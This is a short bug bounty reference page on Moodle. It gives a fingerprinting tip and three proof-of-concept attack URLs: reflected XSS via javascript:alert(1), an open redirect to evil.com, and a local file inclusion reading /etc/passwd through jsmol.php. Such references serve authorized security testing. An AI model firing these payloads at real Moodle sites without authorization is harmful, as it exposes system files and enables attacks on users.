---
source: allaboutbugbounty
source_url: https://github.com/daffainfo/AllAboutBugBounty
source_path: Technologies/Moodle.md
license: unknown (see source repo)
ingested_at: 2026-09-15
vuln_class: moodle
node_type: kb
---

# Moodle Common Bugs

## Introduction
What would you do if you came across a website that uses Moodle?

## How to Detect
If you visit `https://target.com` and see the source code, you will see `<meta name="keywords" content="moodle,`

1. Reflected XSS in /mod/lti/auth.php via "redirect_url" parameter
```
https://target.com/mod/lti/auth.php?redirect_uri=javascript:alert(1)
```

2. Open redirect in /mod/lti/auth.php in "redirect_url" parameter

```
https://target.com/mod/lti/auth.php?redirect_uri=https://evil.com
```

3. LFI /filter/jmol/js/jsmol/php/jsmol.php in "query" parameter

```
https://target.com/filter/jmol/js/jsmol/php/jsmol.php?call=getRawDataFromDatabase&query=file:///etc/passwd
```